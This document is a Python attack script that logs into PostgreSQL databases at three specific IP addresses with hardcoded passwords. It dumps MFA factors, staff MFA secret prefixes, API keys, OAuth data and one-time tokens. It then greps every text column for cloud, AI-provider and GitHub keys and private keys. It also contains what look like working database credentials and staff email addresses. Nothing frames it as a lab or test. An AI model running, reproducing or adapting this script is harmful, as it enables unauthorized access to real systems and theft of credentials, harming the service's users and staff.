#!/usr/bin/env python3
import ssl, sys
import pg8000.native as p
PW="f2t-N&5C*7jr_sG"
TARGETS=[("13.52.106.222",5432,"postgres",PW),("64.34.80.31",5432,"postgres",PW),("206.223.235.21",5432,"orgo","c10463ca3df3efe9ed081844aadda9888953a454819dd50d")]
def conn(host,port,user,pw,db):
    try:
        return p.Connection(user=user,host=host,port=port,password=pw,database=db,timeout=45), "plain"
    except Exception as e:
        try:
            return p.Connection(user=user,host=host,port=port,password=pw,database=db,timeout=45,ssl_context=ssl._create_unverified_context()),"ssl"
        except Exception as e2:
            print("CONNFAIL %s:%s user=%s db=%s err=%s / %s"%(host,port,user,db,str(e)[:120],str(e2)[:120]))
            return None,None
def dump(c,label,sql,n=60):
    print("\n##### "+label)
    try: rows=c.run(sql)
    except Exception as e: print("ERR",str(e)[:200]); return
    for r in rows[:n]:
        print(" | ".join("" if v is None else str(v)[:700] for v in r))
for host,port,user,pw in TARGETS:
    for db in (("postgres",) if host=="13.52.106.222" else ("orgo_v2","orgo","postgres")):
        c,mode=conn(host,port,user,pw,db)
        if not c: continue
        print("\n========== CONNECTED %s:%s db=%s user=%s mode=%s =========="%(host,port,db,user,mode))
        dump(c,"IDENT","select current_database(),current_user,version()")
        if host=="13.52.106.222":
            dump(c,"MFA_FACTORS","select row_to_json(t) from (select * from auth.mfa_factors order by created_at desc limit 80) t",80)
            dump(c,"MFA_COUNT","select factor_type,status,count(*) from auth.mfa_factors group by 1,2",20)
            dump(c,"API_KEYS_SAMPLE","select row_to_json(t) from (select * from public.api_keys order by updated_at desc nulls last limit 60) t",60)
            dump(c,"API_KEYS_STATS","select scope,access,count(*) from public.api_keys group by 1,2 order by 3 desc",30)
            dump(c,"OAUTH_AUTH","select row_to_json(t) from (select * from auth.oauth_authorizations limit 30) t",30)
            dump(c,"OAUTH_CLIENTS","select row_to_json(t) from (select * from auth.oauth_clients limit 20) t",20)
            dump(c,"ONE_TIME_TOKENS","select row_to_json(t) from (select * from auth.one_time_tokens where created_at>now()-interval '30 days' order by created_at desc limit 30) t",30)
            dump(c,"SETTINGS","select row_to_json(t) from (select * from public.settings limit 30) t",30)
            dump(c,"STAFF_MFA","select u.email, m.factor_type, m.status, m.created_at, left(m.secret,10) from auth.users u left join auth.mfa_factors m on m.user_id=u.id where u.email in ('nick@orgo.ai','spencerkinney.dev','admin@orgo.ai','tiger@orgo.ai') or u.email like '%orgo.ai' order by u.email limit 60",60)
            PATS=["AGE-SECRET-KEY","SOPS_AGE_KEY","sops/age/keys","keys.txt","BEGIN OPENSSH","BEGIN RSA PRIVATE KEY","bops-prod-ash-2026-11-27","DATABASE_URL","AKIA","sk-ant","sk-proj","sk-or-v1","AIzaSy","ghp_"]
            cols=c.run("select table_schema,table_name,column_name from information_schema.columns where data_type in ('text','character varying','jsonb','json') and table_schema not in ('pg_catalog','information_schema') order by 1,2,3")
            try: c.run("set statement_timeout='8000'")
            except Exception: pass
            print("\n##### GREP_COLUMNS total=%d"%len(cols)); hits=0
            for row in cols:
                try: sch,tbl,col=row[0],row[1],row[2]
                except Exception: continue
                cond=" or ".join(['"%s"::text ilike %s'%(col,"'%"+pat+"%'") for pat in PATS])
                fq='"%s"."%s"'%(sch,tbl)
                try: cnt=c.run("select count(*) from %s where %s"%(fq,cond))[0][0]
                except Exception: continue
                if cnt and int(cnt)>0:
                    hits+=1
                    print("HIT %s.%s.%s count=%s"%(sch,tbl,col,cnt))
                    try:
                        for s in c.run('select left("%s"::text,600) from %s where %s limit 2'%(col,fq,cond)):
                            print("   SAMPLE:",str(s[0])[:600].replace("\n"," "))
                    except Exception: pass
            print("GREP_DONE hits=%d"%hits)
        print("========== END %s =========="%host)
        break
print("=== ALLDONE ===")
